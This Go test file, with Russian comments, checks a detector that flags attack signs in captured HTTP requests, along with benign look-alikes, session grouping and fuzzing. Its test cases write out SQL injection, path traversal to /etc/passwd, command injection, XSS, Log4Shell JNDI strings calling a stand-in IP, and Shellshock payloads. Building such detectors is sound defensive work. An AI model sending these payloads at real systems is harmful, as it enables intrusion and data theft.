package wire

import (
	"net/url"
	"strings"
	"testing"
)

func signsOf(req string) string {
	var res []string
	signs, _, _ := RequestSigns([]byte(req))
	for _, s := range signs {
		res = append(res, s.Kind+"/"+s.Where+"/"+s.Name)
	}
	return strings.Join(res, " ")
}

func TestAttackSigns(t *testing.T) {
	q := func(v string) string {
		return "GET /p?id=" + url.QueryEscape(v) + "&x=1 HTTP/1.1\r\nHost: a.example\r\n\r\n"
	}
	for _, c := range []struct{ req, want string }{
		{q("1' OR '1'='1"), "sql/address/id"},
		{q("1 or 1=1"), "sql/address/id"},
		{q("1 UNION/**/SELECT null,version()"), "sql/address/id"},
		{q("x'; DROP TABLE users"), "sql/address/id"},
		{q("admin'--"), "sql/address/id"},
		{q("1 AND SLEEP(5)"), "sql/address/id"},
		{q(url.QueryEscape("1' UNION ALL SELECT 1")), "sql/address/id"}, // закодировано дважды
		{q("../../../etc/passwd"), "path/address/id"},
		{"GET /cgi/%2e%2e/%2e%2e/%2e%2e/etc/hosts HTTP/1.1\r\n\r\n", "path/address/"},
		{q("1; cat /etc/hosts"), "cmd/address/id"},
		{q("x|id"), "cmd/address/id"},
		{q("<script>alert(1)</script>"), "xss/address/id"},
		{q("<img src=x onerror=alert(1)>"), "xss/address/id"},
		{"GET / HTTP/1.1\r\nUser-Agent: ${jndi:ldap://192.0.2.1/a}\r\n\r\n", "log4j/header/user-agent"},
		{"GET / HTTP/1.1\r\nUser-Agent: ${${lower:j}ndi:ldap://192.0.2.1/a}\r\n\r\n", "log4j/header/user-agent"},
		{"GET /cgi-bin/a HTTP/1.1\r\nUser-Agent: () { :; }; /bin/ls\r\n\r\n", "shell/header/user-agent"},
		{"POST /login HTTP/1.1\r\nContent-Type: application/x-www-form-urlencoded\r\n\r\nuser=a%27+or+%271%27%3D%271&p=2", "sql/body/user"},
		{"POST /a?x=php://input HTTP/1.1\r\n\r\n", "php/address/x"},

		// обычные запросы
		{q("union station, select seats"), ""},
		{q("O'Brien and sons"), ""},
		{q("rock'n'roll -- best of 1970"), ""},
		{q("Tom & Jerry; season 1"), ""},
		{q("a|b|c"), ""},
		{q("size > 10 or color = red"), ""},
		{q("C:\\Users\\me"), ""},
		{q("sleep (8 hours)"), ""},
		{q("drop table lamp"), ""},
		{"GET /a/../b.css?v=1.2.3&id=5&ls=1 HTTP/1.1\r\nCookie: a=1; id=5; ls=2\r\nReferer: http://a.example/?q=1\r\n\r\n", ""},
		{"POST /j HTTP/1.1\r\nContent-Type: application/json\r\n\r\n{\"a\":\"it's 'x' or 'y' = 'z'\",\"html\":\"<script>\"}", ""},
		{"POST /u HTTP/1.1\r\nContent-Type: image/png\r\n\r\n' or '1'='1", ""},
		{"HTTP/1.1 200 OK\r\n\r\n' or '1'='1", ""},
		{"GET /обрыв?id=1' or '1'='1", ""},
		{"", ""},
	} {
		if got := signsOf(c.req); got != c.want {
			t.Errorf("%q: %q, ожидали %q", c.req, got, c.want)
		}
	}
	_, host, path := RequestSigns([]byte("GET /login?password=hunter2 HTTP/1.1\r\nHost: a.example\r\n\r\n"))
	if host != "a.example" || path != "/login" {
		t.Errorf("%q %q", host, path)
	}
}

func TestSessionAttacks(t *testing.T) {
	bad := "GET /s?q=1%27+or+%271%27%3D%271 HTTP/1.1\r\nHost: shop.example\r\n\r\n"
	a := newTalk(t, 50000, 80)
	a.segment = 25 // признак разбит на пакеты
	a.send(0, get("/ok")).send(1, reply("", "x")).send(0, bad).send(1, "HTTP/1.1 500 Oops\r\nContent-Length: 0\r\n\r\n")
	b := newTalk(t, 50001, 80)
	b.send(0, get("/fine")).send(1, reply("", "x"))
	s := sessionOf(t, a.pkts, b.pkts)
	for expr, want := range map[string][2]int{"": {1, 3}, "tcp.stream == 0": {1, 2}, "tcp.stream == 1": {0, 1}} {
		r, err := s.Attacks(t.Context(), expr)
		if err != nil || len(r.Items) != want[0] || r.Requests != want[1] {
			t.Fatalf("%q: %+v %v", expr, r, err)
		}
		if want[0] == 0 {
			continue
		}
		if i := r.Items[0]; i.Kind != "sql" || i.Status != 500 || i.Host != "shop.example" || i.Path != "/s" || i.Name != "q" || i.No == 0 || i.Stream != 0 || !strings.Contains(i.Server, ":80") {
			t.Errorf("%+v", i)
		}
	}
	if _, err := s.Attacks(t.Context(), "tcp.prt == 1"); err == nil {
		t.Error("ошибка фильтра потерялась")
	}
}

func TestAttackTextsAreTranslated(t *testing.T) {
	d := loadDict(t)
	for _, r := range attackRules {
		if s := attackTitles[r.kind]; s == "" || d.leftover(s) != "" {
			t.Errorf("%s: %q, без перевода %q", r.kind, s, d.leftover(s))
		}
	}
}

func FuzzAttacks(f *testing.F) {
	f.Add([]byte("GET /p?a=%27+or+1%3D1&%zz=%u0 HTTP/1.1\r\nCookie: ${jndi:\r\nContent-Type: text/xml\r\n\r\n../../"))
	f.Add([]byte("POST / HTTP/1.1\r\nContent-Type: application/x-www-form-urlencoded\r\n\r\n&&=&a=1;id"))
	f.Fuzz(func(t *testing.T, b []byte) {
		if len(b) > 1<<16 {
			return
		}
		signs, _, _ := RequestSigns(b)
		for _, s := range signs {
			if len([]rune(s.Sample)) > 81 || s.Title == "" {
				t.Errorf("%+v", s)
			}
		}
		c := newTalk(t, 50000, 80)
		s := sessionOf(t, c.send(0, string(b)).pkts)
		if _, err := s.Attacks(t.Context(), ""); err != nil {
			t.Error(err)
		}
	})
}
